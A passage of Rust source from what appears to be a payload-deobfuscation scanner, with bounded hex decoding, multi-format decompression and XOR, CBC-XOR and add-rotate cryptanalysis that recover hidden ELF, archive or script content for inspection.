            return None;
        }
        let bytes = (val as u32).to_be_bytes();
        if let Some(prefix) = bytes.get(..glen.saturating_sub(1)) {
            out.extend_from_slice(prefix);
        }
    }
    if out.len() >= 8 {
        Some(out)
    } else {
        None
    }
}

fn decode_hex_flex(tok: &str) -> Option<Vec<u8>> {
    let clean: Vec<u8> = tok.bytes().filter(|b| !b.is_ascii_whitespace()).collect();
    if clean.len() < 16 || !clean.len().is_multiple_of(2) {
        return None;
    }
    let mut out = Vec::with_capacity(clean.len() / 2);
    for pair in clean.chunks_exact(2) {
        let [a, b] = *pair else {
            continue;
        };
        let hi = hex_nibble(a)?;
        let lo = hex_nibble(b)?;
        out.push((hi << 4) | lo);
        if out.len() >= MAX_ITEM_DECODED_BYTES {
            break;
        }
    }
    if out.len() >= 8 {
        Some(out)
    } else {
        None
    }
}

#[inline]
fn hex_nibble(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

// ---------------------------------------------------------------------------
// Bounded Decompression on Decoded Payloads (+ BZ2/XZ/LZMA magic detection)
// ---------------------------------------------------------------------------
enum DecompOutcome {
    Decompressed(&'static str, Vec<u8>),
    DetectedCompressedMagic(&'static str),
    None,
}

fn try_decompress_decoded(
    raw: &[u8],
    has_raw_deflate_hint: bool,
    coverage_gaps: &mut Vec<String>,
) -> DecompOutcome {
    if raw.len() < 9 {
        return DecompOutcome::None;
    }
    if is_valid_gzip_at(raw, 0) {
        let (out, lim) = safe_decompress_stream_bounded(raw, Codec::Gzip, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            return DecompOutcome::Decompressed("gzip", d);
        }
    }
    if is_valid_zstd_at(raw, 0) {
        let (out, lim) = decode_zstd_bounded(raw, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            return DecompOutcome::Decompressed("zstd", d);
        }
        return DecompOutcome::DetectedCompressedMagic("zstd");
    }
    if is_valid_bz2_at(raw, 0) {
        let (out, lim) = decode_bz2_bounded(raw, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            return DecompOutcome::Decompressed("bz2", d);
        }
        return DecompOutcome::DetectedCompressedMagic("bz2");
    }
    if is_valid_xz_at(raw, 0) {
        let (out, lim) = decode_xz_bounded(raw, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            return DecompOutcome::Decompressed("xz", d);
        }
        return DecompOutcome::DetectedCompressedMagic("xz");
    }
    if raw.len() >= 13 && raw.starts_with(&[0x5D, 0x00, 0x00]) {
        let (out, lim) = decode_lzma_alone_bounded(raw, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            return DecompOutcome::Decompressed("lzma", d);
        }
        return DecompOutcome::DetectedCompressedMagic("lzma");
    }
    // Zlib header check: CMF=0x78 and (CMF*256 + FLG) % 31 == 0
    if raw.get(..2).is_some_and(|hdr| match *hdr {
        [0x78, flg] => (0x78u16 * 256 + u16::from(flg)).is_multiple_of(31),
        _ => false,
    }) {
        let (out, lim) = safe_decompress_stream_bounded(raw, Codec::Zlib, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            return DecompOutcome::Decompressed("zlib", d);
        }
    }
    if has_raw_deflate_hint && printable_ratio(raw) < 0.70 {
        let (out, lim) =
            safe_decompress_stream_bounded(raw, Codec::RawDeflate, MAX_ITEM_DECODED_BYTES);
        if let Some(l) = lim {
            coverage_gaps.push(l);
        }
        if let Some(d) = out {
            if d.len() >= 8 && printable_ratio(&d) >= 0.65 {
                return DecompOutcome::Decompressed("raw_deflate", d);
            }
        }
    }
    DecompOutcome::None
}

// ---------------------------------------------------------------------------
// Fast O(n) Single-Byte & Multi-Byte XOR Cryptanalysis (Crib-Gated, Zero-FP)
// ---------------------------------------------------------------------------
fn count_xor_cribs(buf: &[u8]) -> usize {
    let mut hits = HashSet::new();
    for mat in rx().xor_crib_ac.find_iter(buf) {
        hits.insert(mat.pattern().as_usize());
        if hits.len() >= 4 {
            break;
        }
    }
    hits.len()
}

fn xor_repeat(data: &[u8], key: &[u8]) -> Vec<u8> {
    if key.is_empty() {
        return data.to_vec();
    }
    data.iter()
        .zip(key.iter().cycle())
        .map(|(&b, &k)| b ^ k)
        .collect()
}

fn extract_short_key_literals(text: &str) -> Vec<Vec<u8>> {
    let mut keys = Vec::new();
    let mut seen = HashSet::new();
    for cap in rx().re_short_key.captures_iter(text).take(64) {
        let lit = cap.get(1).or_else(|| cap.get(2)).map(|m| m.as_str()).unwrap_or("");
        if lit.len() >= 2 && lit.len() <= 16 && seen.insert(lit.to_string()) {
            keys.push(lit.as_bytes().to_vec());
        }
    }
    keys
}

fn cryptanalyze_xor_blob(
    blob: &[u8],
    hint_keys: &[Vec<u8>],
) -> Option<(&'static str, Vec<u8>, Vec<u8>)> {
    if blob.len() < 16 || printable_ratio(blob) >= 0.85 {
        return None;
    }
    let sample = blob
        .get(..blob.len().min(MAX_ITEM_DECODED_BYTES))
        .unwrap_or(blob);
    let prefix = sample.get(..sample.len().min(256)).unwrap_or(sample);

    // 0. Try explicit short key literals extracted from the script first (O(1)!)
    for key in hint_keys {
        if key.is_empty() || key.iter().all(|&b| b == 0) {
            continue;
        }
        let dec_p = xor_repeat(prefix, key);
        if printable_ratio(&dec_p) >= 0.85 {
            let dec = xor_repeat(sample, key);
            if printable_ratio(&dec) >= 0.85 && count_xor_cribs(&dec) >= 1 {
                let kind = if key.len() == 1 { "single" } else { "multi" };
                return Some((kind, key.clone(), dec));
            }
        }
    }

    // 1. Single-byte XOR (keys 1..=255)
    let mut best_single: Option<(usize, u8, Vec<u8>)> = None;
    for k in 1u8..=255 {
        let mut p_ok = 0usize;
        for &b in prefix {
            if is_printable(b ^ k) {
                p_ok += 1;
            }
        }
        if (p_ok as f64 / prefix.len() as f64) < 0.85 {
            continue;
        }
        let dec: Vec<u8> = sample.iter().map(|&b| b ^ k).collect();
        if printable_ratio(&dec) < 0.85 {
            continue;
        }
        let cribs = count_xor_cribs(&dec);
        if cribs >= 1 {
            let take = match &best_single {
                None => true,
                Some((prev, _, _)) => cribs > *prev,
            };
            if take {
                best_single = Some((cribs, k, dec));
                if cribs >= 3 {
                    break;
                }
            }
        }
    }
    if let Some((_, k, dec)) = best_single {
        return Some(("single", vec![k], dec));
    }

    // 2. Multi-byte XOR (key lengths 2..=8) via prefix-crib recovery
    if sample.len() >= 24 {
        for &crib in XOR_PREFIX_CRIBS {
            if sample.len() < crib.len() {
                continue;
            }
            for klen in 2usize..=8 {
                if crib.len() < klen {
                    continue;
                }
                let key: Vec<u8> = sample
                    .iter()
                    .zip(crib.iter())
                    .take(klen)
                    .map(|(&s, &c)| s ^ c)
                    .collect();
                let first_k = key.first().copied().unwrap_or(0);
                if key.iter().all(|&b| b == 0) || key.iter().all(|&b| b == first_k) {
                    continue;
                }
                // Check consistency on remaining crib bytes
                let consistent = sample
                    .iter()
                    .zip(crib.iter())
                    .enumerate()
                    .skip(klen)
                    .all(|(i, (&s, &c))| key.get(i % klen).is_some_and(|&k| (s ^ k) == c));
                if !consistent {
                    continue;
                }
                let dec_p = xor_repeat(prefix, &key);
                if printable_ratio(&dec_p) >= 0.85 {
                    let dec = xor_repeat(sample, &key);
                    if printable_ratio(&dec) >= 0.85 && count_xor_cribs(&dec) >= 1 {
                        return Some(("multi", key, dec));
                    }
                }
            }
        }
    }

    None
}

// ---------------------------------------------------------------------------
// Raw-Buffer Statistical Cryptanalysis (1..32B IoC XOR, CBC-XOR, ADD+ROT,
// Linear ADD+ROT, & Low-IoC Known-Plaintext ELF/GZIP/ZIP Anchors)
// Strictly bounded & verified — NEVER fires standalone without Stage 2/3/0!
// ---------------------------------------------------------------------------
const MAX_RAW_CRYPT_INPUT: usize = 2 * 1024 * 1024;
const MAX_RAW_CRYPT_SAMPLE: usize = 16_384;
const MAX_RAW_CRYPT_IOC_SAMPLE: usize = 8_192;
const MAX_RAW_CRYPT_BINARY_OUT: usize = 256 * 1024;

fn ascii_weights() -> &'static [f64; 256] {
    static CELL: OnceLock<[f64; 256]> = OnceLock::new();
    CELL.get_or_init(|| {
        let mut w = [-6.0f64; 256];
        for &(b, val) in &[(b'\n', 2.2), (b'\r', 0.8), (b'\t', 1.6), (b' ', 3.4)] {
            if let Some(slot) = w.get_mut(b as usize) {
                *slot = val;
            }
        }

        let letters: &[u8; 26] = b"etaoinshrdlcumwfgypbvkjxqz";
        let scores: [f64; 26] = [
            3.2, 2.9, 2.7, 2.6, 2.6, 2.5, 2.4, 2.2, 2.3, 2.1, 2.0, 2.1, 1.9, 1.9, 1.6, 1.7, 1.6,
            1.8, 1.5, 1.4, 1.3, 1.2, 0.8, 0.9, 0.7, 0.8,
        ];
        for (&lc, &sc) in letters.iter().zip(scores.iter()) {
            if let Some(slot) = w.get_mut(lc as usize) {
                *slot = sc;
            }
            let uc = lc.to_ascii_uppercase();
            if let Some(slot) = w.get_mut(uc as usize) {
                *slot = sc * 0.72;
            }
        }
        for d in b'0'..=b'9' {
            if let Some(slot) = w.get_mut(d as usize) {
                *slot = 1.3;
            }
        }
        for &p in b".,:/_-()[]{}=;'\"$<>!+*#\\" {
            if let Some(slot) = w.get_mut(p as usize) {
                *slot = 1.1;
            }
        }
        for c in 0x21u8..=0x7Eu8 {
            if let Some(slot) = w.get_mut(c as usize) {
                if *slot < 0.0 {
                    *slot = 0.15;
                }
            }
        }
        w
    })
}

fn is_valid_printable_utf8_sample(buf: &[u8]) -> bool {
    let sample = buf.get(..buf.len().min(4096)).unwrap_or(buf);
    if sample.is_empty() {
        return false;
    }
    let valid_slice = match std::str::from_utf8(sample) {
        Ok(s) => s,
        Err(e) if e.error_len().is_none() && e.valid_up_to() >= sample.len().saturating_sub(3) => {
            std::str::from_utf8(sample.get(..e.valid_up_to()).unwrap_or(&[])).unwrap_or("")
        }
        Err(_) => return false,
    };
    if valid_slice.is_empty() {
        return false;
    }
    let mut total = 0usize;
    let mut ok = 0usize;
    let mut non_ascii = 0usize;
    for ch in valid_slice.chars() {
        total += 1;
        let cp = ch as u32;
        if cp < 0x80 {
            if is_printable(cp as u8) {
                ok += 1;
            } else {
                return false;
            }
        } else if (0x80..=0x9F).contains(&cp) {
            return false;
        } else {
            ok += 1;
            non_ascii += 1;
        }
    }
    non_ascii > 0 && total > 0 && (ok as f64 / total as f64) >= 0.90
}

fn has_known_plaintext_header(buf: &[u8]) -> bool {
    if buf.len() < 8 {
        return false;
    }
    if is_likely_binary_non_script(buf) {
        return true;
    }
    buf.starts_with(b"%PDF-")
        || buf.starts_with(b"#!/")
        || buf.starts_with(b"!<arch>\n")
        || buf.starts_with(b"070701")
        || buf.starts_with(b"070702")
        || (buf.len() >= 512 && crate::stage0::is_valid_tar_header(buf))
}

#[inline]
fn quick_magic4(b0: u8, b1: u8, b2: u8, b3: u8) -> bool {
    (b0 == 0x7F && b1 == b'E' && b2 == b'L' && b3 == b'F')
        || (b0 == b'#' && b1 == b'!' && b2 == b'/')
        || (b0 == b'P' && b1 == b'K' && b2 == 0x03 && b3 == 0x04)
        || (b0 == 0x1F && b1 == 0x8B && b2 == 0x08)
        || (b0 == 0x28 && b1 == 0xB5 && b2 == 0x2F && b3 == 0xFD)
}

fn validate_recovered_elf_strict(dec: &[u8]) -> bool {
    if dec.len() < 52 || !dec.starts_with(b"\x7fELF") {
        return false;
    }
    let (Some(&ei_class), Some(&ei_data), Some(&ei_ver)) = (dec.get(4), dec.get(5), dec.get(6))
    else {
        return false;
    };
    if (ei_class != 1 && ei_class != 2) || (ei_data != 1 && ei_data != 2) || ei_ver != 1 {
        return false;
    }
    if dec.get(9..16) != Some(&[0u8; 7][..]) {
        return false;
    }
    let le = ei_data == 1;
    let r16 = |off: usize| -> Option<u16> {
        let b: [u8; 2] = dec.get(off..off.checked_add(2)?)?.try_into().ok()?;
        Some(if le { u16::from_le_bytes(b) } else { u16::from_be_bytes(b) })
    };
    let r32 = |off: usize| -> Option<u32> {
        let b: [u8; 4] = dec.get(off..off.checked_add(4)?)?.try_into().ok()?;
        Some(if le { u32::from_le_bytes(b) } else { u32::from_be_bytes(b) })
    };
    let r64 = |off: usize| -> Option<u64> {
        let b: [u8; 8] = dec.get(off..off.checked_add(8)?)?.try_into().ok()?;
        Some(if le { u64::from_le_bytes(b) } else { u64::from_be_bytes(b) })
    };
    let Some(e_type) = r16(16) else { return false };
    let Some(e_machine) = r16(18) else { return false };
    let Some(e_version) = r32(20) else { return false };
    let mach_ok = matches!(e_machine, 3 | 40 | 62 | 183 | 243 | 247);
    if !(1..=4).contains(&e_type) || !mach_ok || e_version != 1 {
        return false;
    }
    if ei_class == 2 {
        if dec.len() < 64 {
            return false;
        }
        let e_phoff = r64(32).unwrap_or(u64::MAX);
        let e_ehsize = r16(52).unwrap_or(0);
        let e_phentsize = r16(54).unwrap_or(0);
        let e_phnum = r16(56).unwrap_or(u16::MAX);
        let e_shentsize = r16(58).unwrap_or(0);
        e_ehsize == 64
            && (e_phentsize == 0 || e_phentsize == 56)
            && (e_phoff == 0 || e_phoff == 64)
            && e_phnum <= 64
            && (e_shentsize == 0 || e_shentsize == 64)
    } else {
        let e_phoff = r32(28).unwrap_or(u32::MAX);
        let e_ehsize = r16(40).unwrap_or(0);
        let e_phentsize = r16(42).unwrap_or(0);
        let e_phnum = r16(44).unwrap_or(u16::MAX);
        let e_shentsize = r16(46).unwrap_or(0);
        e_ehsize == 52
            && (e_phentsize == 0 || e_phentsize == 32)
            && (e_phoff == 0 || e_phoff == 52)
            && e_phnum <= 64
            && (e_shentsize == 0 || e_shentsize == 40)
    }
}

fn validate_recovered_gzip_strict(dec: &[u8]) -> bool {
    if dec.len() < 20 || !is_valid_gzip_at(dec, 0) {
        return false;
    }
    let (Some(&xfl), Some(&osb)) = (dec.get(8), dec.get(9)) else {
        return false;
    };
    if !matches!(xfl, 0 | 2 | 4) || (osb > 13 && osb != 255) {
        return false;
    }
    safe_decompress_stream_bounded(dec, Codec::Gzip, MAX_ITEM_DECODED_BYTES)
        .0
        .is_some_and(|d| d.len() >= 12)
}

fn validate_recovered_zip_strict(dec: &[u8]) -> bool {
    if dec.len() < 34 || !dec.starts_with(b"PK\x03\x04") {
        return false;
    }
    let method = dec
        .get(8..10)
        .and_then(|s| <[u8; 2]>::try_from(s).ok())
        .map(u16::from_le_bytes)
        .unwrap_or(99);
    let name_len = dec
        .get(26..28)
        .and_then(|s| <[u8; 2]>::try_from(s).ok())
        .map(u16::from_le_bytes)
        .unwrap_or(0) as usize;
    matches!(method, 0 | 8) && (1..=256).contains(&name_len) && 30 + name_len < dec.len()
}

fn accept_recovered_text(dec: &[u8]) -> bool {
    if dec.len() < 16 {
        return false;
    }
    let w = ascii_weights();
    let mut pr = 0usize;
    let mut alpha = 0usize;
    let mut ws = 0usize;
    let mut wsum = 0.0f64;
    for &b in dec {
        if is_printable(b) {
            pr += 1;
        }
        if b.is_ascii_alphabetic() {
            alpha += 1;
        }
        if matches!(b, b' ' | b'\n' | b'\r' | b'\t') {
            ws += 1;
        }
        wsum += w.get(b as usize).copied().unwrap_or(-6.0);
    }
    let n = dec.len() as f64;
    let pr_ratio = pr as f64 / n;
    let alpha_ratio = alpha as f64 / n;
    let ws_ratio = ws as f64 / n;
    let mean_w = wsum / n;

    if dec.starts_with(b"#!/") && pr_ratio >= 0.85 && dec.contains(&b'\n') {
        return true;
    }
    pr_ratio >= 0.88
        && alpha_ratio >= 0.30
        && ws_ratio >= 0.04
        && mean_w >= 1.25
        && count_xor_cribs(dec) >= 1
}

struct RawCryptHit {
    tag: String,
    is_binary_reentry: bool,
    decrypted: Vec<u8>,
}

fn looks_like_readable_text(buf: &[u8]) -> bool {
    let take = buf.len().min(4096);
    let Some(sample) = buf.get(..take) else {
        return false;
    };
    if sample.is_empty() {
        return false;
    }
    let w = ascii_weights();
    let mut pr = 0usize;
    let mut ws = 0usize;
    let mut alpha = 0usize;
    let mut b64_like = 0usize;
    let mut wsum = 0.0f64;
    for &b in sample {
        if is_printable(b) {
            pr += 1;
        }
        if b.is_ascii_alphabetic() {
            alpha += 1;
        }
        if matches!(b, b' ' | b'\n' | b'\r' | b'\t') {
            ws += 1;
            b64_like += 1;
        } else if b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_') {
            b64_like += 1;
        }
        wsum += w.get(b as usize).copied().unwrap_or(-6.0);
    }
    let n = sample.len() as f64;
    let pr_ratio = pr as f64 / n;
    let ws_ratio = ws as f64 / n;
    let alpha_ratio = alpha as f64 / n;
    let b64_ratio = b64_like as f64 / n;
    let mean_w = wsum / n;

    // Pure Base64/Hex/PEM text should go to codec unwrap, not raw XOR cryptanalysis
    if pr_ratio >= 0.95 && (b64_ratio >= 0.96 || sample.starts_with(b"-----BEGIN ")) {
        return true;
    }
    // Normal ASCII English/code text has high printability, whitespace, alphabetic density, and English weight
    if pr_ratio >= 0.85 && ws_ratio >= 0.045 && alpha_ratio >= 0.30 && mean_w >= 1.20 {
        return true;
    }
    is_valid_printable_utf8_sample(sample)
}

fn cryptanalyze_raw_buffer(blob: &[u8]) -> Option<RawCryptHit> {
    if blob.len() < 16 || blob.len() > MAX_RAW_CRYPT_INPUT {
        return None;
    }
    if has_known_plaintext_header(blob) || looks_like_readable_text(blob) {
        return None;
    }

    let w = ascii_weights();
    let slen = blob.len().min(MAX_RAW_CRYPT_SAMPLE);
    let sample = blob.get(..slen)?;
    let full_text_cap = blob.len().min(MAX_ITEM_DECODED_BYTES);
    let full_bin_cap = blob.len().min(MAX_RAW_CRYPT_BINARY_OUT);

    let mut hist = [0u32; 256];
    for &b in sample {
        if let Some(c) = hist.get_mut(b as usize) {
            *c += 1;
        }
    }
    let (Some(&b0), Some(&b1), Some(&b2), Some(&b3)) =
        (sample.first(), sample.get(1), sample.get(2), sample.get(3))
    else {
        return None;
    };

    let check_binary_or_text = |tag: String,
                                dec_sample: &[u8],
                                decrypt_full: &dyn Fn(&[u8]) -> Vec<u8>|
     -> Option<RawCryptHit> {
        if validate_recovered_elf_strict(dec_sample) {
            let full = decrypt_full(blob.get(..full_bin_cap).unwrap_or(blob));
            if validate_recovered_elf_strict(&full) {
                return Some(RawCryptHit {
                    tag,
                    is_binary_reentry: true,
                    decrypted: full,
                });
            }
        }
        if validate_recovered_zip_strict(dec_sample) {
            let full = decrypt_full(blob.get(..full_bin_cap).unwrap_or(blob));
            return Some(RawCryptHit {
                tag,
                is_binary_reentry: true,
                decrypted: full,
            });
        }
        if dec_sample.starts_with(b"\x1f\x8b\x08") {
            let full = decrypt_full(blob.get(..full_bin_cap).unwrap_or(blob));
            if validate_recovered_gzip_strict(&full) {
                return Some(RawCryptHit {
                    tag,
                    is_binary_reentry: true,
                    decrypted: full,
                });
            }
        }
        if accept_recovered_text(dec_sample) {
            let full = decrypt_full(blob.get(..full_text_cap).unwrap_or(blob));
            return Some(RawCryptHit {
                tag,
                is_binary_reentry: false,
                decrypted: full,
            });
        }
        None
    };

    // 1. Single-Byte XOR (keys 1..=255) via O(256) histogram + magic prefix check
    let mut top_w = [-1e9f64; 3];
    let mut top_k = [0u8; 3];
    for k in 1u8..=255 {
        if quick_magic4(b0 ^ k, b1 ^ k, b2 ^ k, b3 ^ k) {
            let dec_s: Vec<u8> = sample.iter().map(|&b| b ^ k).collect();
            if let Some(hit) = check_binary_or_text(
                format!("raw_xor_1b_0x{k:02x}"),
                &dec_s,
                &|src| src.iter().map(|&b| b ^ k).collect(),
            ) {
                return Some(hit);
            }
        }
        let mut ws = 0.0f64;
        for (b, &cnt) in hist.iter().enumerate() {
            if cnt > 0 {
                ws += (cnt as f64) * w.get(b ^ (k as usize)).copied().unwrap_or(-6.0);
            }
        }
        let mw = ws / (slen as f64);
        if mw > top_w[2] {
            top_w[2] = mw;
            top_k[2] = k;
            let mut t = 2usize;
            while t > 0 && top_w.get(t) > top_w.get(t - 1) {
                top_w.swap(t, t - 1);
                top_k.swap(t, t - 1);
                t -= 1;
            }
        }
    }
    for (&mw, &k) in top_w.iter().zip(top_k.iter()) {
        if k > 0 && mw >= 1.05 {
            let dec_s: Vec<u8> = sample.iter().map(|&b| b ^ k).collect();
            if accept_recovered_text(&dec_s) {
                let full: Vec<u8> = blob
                    .get(..full_text_cap)
                    .unwrap_or(blob)
                    .iter()
                    .map(|&b| b ^ k)
                    .collect();
                return Some(RawCryptHit {
                    tag: format!("raw_xor_1b_0x{k:02x}"),
                    is_binary_reentry: false,
                    decrypted: full,
                });
            }
        }
    }

    // 2. Rolling CBC-XOR: pt[i] = ct[i] ^ ct[i-1] ^ k (k = 0..=255)
    if slen >= 24 {
        let mut dhist = [0u32; 256];
        for pair in sample.windows(2) {
            if let [prev, cur] = *pair {
                if let Some(c) = dhist.get_mut((cur ^ prev) as usize) {
                    *c += 1;
                }
            }
        }
        let mut best_cbc_w = -1e9f64;
        let mut best_cbc_k = 0u8;
        for k in 0u8..=255 {
            let mut ws = 0.0f64;
            for (b, &cnt) in dhist.iter().enumerate() {
                if cnt > 0 {
                    ws += (cnt as f64) * w.get(b ^ (k as usize)).copied().unwrap_or(-6.0);
                }
            }
            let mw = ws / ((slen - 1) as f64);
            if mw > best_cbc_w {
                best_cbc_w = mw;
                best_cbc_k = k;
            }
        }
        if best_cbc_w >= 1.10 {
            let k = best_cbc_k;
            let decrypt_cbc = |src: &[u8]| -> Vec<u8> {
                let mut out = Vec::with_capacity(src.len());
                if let Some(&first) = src.first() {
                    out.push(first ^ k);
                }
                for pair in src.windows(2) {
                    if let [prev, cur] = *pair {
                        out.push(cur ^ prev ^ k);
                    }
                }
                if out.get(1..3) == Some(b"!/") {
                    if let Some(slot) = out.first_mut() {
                        *slot = b'#';
                    }
                }
                out
            };
            let dec_s = decrypt_cbc(sample);
            let check_slice = dec_s.get(1..).unwrap_or(&dec_s);
            if accept_recovered_text(&dec_s) || accept_recovered_text(check_slice) {
                let full = decrypt_cbc(blob.get(..full_text_cap).unwrap_or(blob));
                return Some(RawCryptHit {
                    tag: format!("raw_cbc_xor_0x{k:02x}"),
                    is_binary_reentry: false,
                    decrypted: full,
                });
            }
        }
    }

    // 3. Constant Additive + Bit-Rotate: pt[i] = ror8(ct[i], r).wrapping_sub(k)
    {
        let mut best_ar_w = -1e9f64;
        let mut best_ar_r = 0u32;
        let mut best_ar_k = 0u8;
        for r in 0u32..=7 {
            let mut rhist = [0u32; 256];
            for (b, &cnt) in hist.iter().enumerate() {
                if cnt > 0 {
                    let rb = (b as u8).rotate_right(r) as usize;
                    if let Some(c) = rhist.get_mut(rb) {
                        *c += cnt;
                    }
                }
            }
            let r0 = b0.rotate_right(r);
            let r1 = b1.rotate_right(r);
            let r2 = b2.rotate_right(r);
            let r3 = b3.rotate_right(r);
            for k in 0u8..=255 {
                if r == 0 && k == 0 {
                    continue;
                }
                if quick_magic4(
                    r0.wrapping_sub(k),
                    r1.wrapping_sub(k),
                    r2.wrapping_sub(k),
                    r3.wrapping_sub(k),
                ) {
                    let dec_s: Vec<u8> = sample
                        .iter()
                        .map(|&b| b.rotate_right(r).wrapping_sub(k))
                        .collect();
                    if let Some(hit) = check_binary_or_text(
                        format!("raw_add_rot_r{r}_k{k:02x}"),
                        &dec_s,
                        &|src| {
                            src.iter()
                                .map(|&b| b.rotate_right(r).wrapping_sub(k))
                                .collect()
                        },
                    ) {
                        return Some(hit);
                    }
                }
                let mut ws = 0.0f64;
                for (b, &cnt) in rhist.iter().enumerate() {
                    if cnt > 0 {
                        let p = (b as u8).wrapping_sub(k) as usize;
                        ws += (cnt as f64) * w.get(p).copied().unwrap_or(-6.0);
                    }
                }
                let mw = ws / (slen as f64);
                if mw > best_ar_w {
                    best_ar_w = mw;
                    best_ar_r = r;
                    best_ar_k = k;
                }
            }
        }
        if best_ar_w >= 1.15 && (best_ar_r != 0 || best_ar_k != 0) {
            let (r, k) = (best_ar_r, best_ar_k);
            let dec_s: Vec<u8> = sample
                .iter()
                .map(|&b| b.rotate_right(r).wrapping_sub(k))
                .collect();
            if accept_recovered_text(&dec_s) {
                let full: Vec<u8> = blob
                    .get(..full_text_cap)
                    .unwrap_or(blob)
                    .iter()
                    .map(|&b| b.rotate_right(r).wrapping_sub(k))
                    .collect();
                return Some(RawCryptHit {
                    tag: format!("raw_add_rot_r{r}_k{k:02x}"),
                    is_binary_reentry: false,
                    decrypted: full,
                });
            }
        }
    }

    // 4. Position-Dependent Linear ADD+ROT: pt[i] = ror8(ct[i], r) - (bias + i * step)
    if slen >= 24 {
        const MAGICS: &[(&[u8], usize)] = &[
            (b"#!/\0", 3),
            (b"\x7fELF", 4),
            (b"PK\x03\x04", 4),
            (b"\x1f\x8b\x08\0", 3),
        ];
        for r in 0u32..=7 {
            let r0 = b0.rotate_right(r);
            let r1 = b1.rotate_right(r);
            let r2 = b2.rotate_right(r);
            let r3 = b3.rotate_right(r);
            for &(m, mlen) in MAGICS {
                let (Some(&m0), Some(&m1), Some(&m2), Some(&m3)) =
                    (m.first(), m.get(1), m.get(2), m.get(3))
                else {
                    continue;
                };
                let bias = r0.wrapping_sub(m0);
                let step = r1.wrapping_sub(m1).wrapping_sub(bias);
                if step == 0 {
                    continue;
                }
                if r2.wrapping_sub(bias.wrapping_add(step.wrapping_mul(2))) != m2 {
                    continue;
                }
                if mlen == 4 && r3.wrapping_sub(bias.wrapping_add(step.wrapping_mul(3))) != m3 {
                    continue;
                }
                let dec_lin = |src: &[u8]| -> Vec<u8> {
                    src.iter()
                        .enumerate()
                        .map(|(i, &b)| {
                            let delta = bias.wrapping_add((i as u8).wrapping_mul(step));
                            b.rotate_right(r).wrapping_sub(delta)
                        })
                        .collect()
                };
                let dec_s = dec_lin(sample);
                if let Some(hit) = check_binary_or_text(
                    format!("raw_add_rot_lin_r{r}_b{bias:02x}_s{step:02x}"),
                    &dec_s,
                    &dec_lin,
                ) {
                    return Some(hit);
                }
            }
        }
        // General ASCII fallback via first-difference mode (for scripts without #!/ magic)
        let probe_len = slen.min(1024);
        let probe = sample.get(..probe_len).unwrap_or(sample);
        for r in 0u32..=7 {
            let mut dh = [0u32; 256];
            let mut prev = b0.rotate_right(r);
            for &cb in probe.iter().skip(1) {
                let cur = cb.rotate_right(r);
                let diff = cur.wrapping_sub(prev) as usize;
                if let Some(c) = dh.get_mut(diff) {
                    *c += 1;
                }
                prev = cur;
            }
            let mut top_dc = [0u32; 3];
            let mut top_st = [0u8; 3];
            for s in 1u8..=255 {
                let cnt = dh.get(s as usize).copied().unwrap_or(0);
                if cnt > top_dc[2] {
                    top_dc[2] = cnt;
                    top_st[2] = s;
                    let mut t = 2usize;
                    while t > 0 && top_dc.get(t) > top_dc.get(t - 1) {
                        top_dc.swap(t, t - 1);
                        top_st.swap(t, t - 1);
                        t -= 1;
                    }
                }
            }
            for (&cnt, &step) in top_dc.iter().zip(top_st.iter()) {
                if step == 0 || cnt < 4 {
                    continue;
                }
                let mut uh = [0u32; 256];
                for (i, &cb) in probe.iter().enumerate() {
                    let u = cb
                        .rotate_right(r)
                        .wrapping_sub((i as u8).wrapping_mul(step)) as usize;
                    if let Some(c) = uh.get_mut(u) {
                        *c += 1;
                    }
                }
                let mut best_bw = -1e9f64;
                let mut best_b = 0u8;
                for bias in 0u8..=255 {
                    let mut ws = 0.0f64;
                    for (v, &c) in uh.iter().enumerate() {
                        if c > 0 {
                            let p = (v as u8).wrapping_sub(bias) as usize;
                            ws += (c as f64) * w.get(p).copied().unwrap_or(-6.0);
                        }
                    }
                    let mw = ws / (probe_len as f64);
                    if mw > best_bw {
                        best_bw = mw;
                        best_b = bias;
                    }
                }
                if best_bw >= 1.25 {
                    let bias = best_b;
                    let dec_s: Vec<u8> = sample
                        .iter()
                        .enumerate()
                        .map(|(i, &b)| {
                            let delta = bias.wrapping_add((i as u8).wrapping_mul(step));
                            b.rotate_right(r).wrapping_sub(delta)
                        })
                        .collect();
                    if accept_recovered_text(&dec_s) {
                        let full: Vec<u8> = blob
                            .get(..full_text_cap)
                            .unwrap_or(blob)
                            .iter()
                            .enumerate()
                            .map(|(i, &b)| {
                                let delta = bias.wrapping_add((i as u8).wrapping_mul(step));
                                b.rotate_right(r).wrapping_sub(delta)
                            })
                            .collect();
                        return Some(RawCryptHit {
                            tag: format!("raw_add_rot_lin_r{r}_b{bias:02x}_s{step:02x}"),
                            is_binary_reentry: false,
                            decrypted: full,
                        });
                    }
                }
            }
        }
    }

    // 5. Multi-Byte Repeating-Key XOR (keylen 2..=32) via Normalized Per-Column IoC
    if slen >= 32 {
        let num1: f64 = hist
            .iter()
            .filter(|&&c| c > 1)
            .map(|&c| (c as f64) * ((c - 1) as f64))
            .sum();
        let ioc1 = num1 / ((slen as f64) * ((slen - 1) as f64));

        let ioc_len = slen.min(MAX_RAW_CRYPT_IOC_SAMPLE);
        let ioc_buf = sample.get(..ioc_len).unwrap_or(sample);
        let max_klen = (ioc_len / 3).min(32);
        let mut ioc_vals = [0.0f64; 33];

        for klen in 2..=max_klen {
            let mut ioc_sum = 0.0f64;
            for r in 0..klen {
                let mut ch = [0u32; 256];
                let mut nr = 0usize;
                let mut idx = r;
                while let Some(&bv) = ioc_buf.get(idx) {
                    if let Some(c) = ch.get_mut(bv as usize) {
                        *c += 1;
                    }
                    nr += 1;
                    idx += klen;
                }
                if nr > 1 {
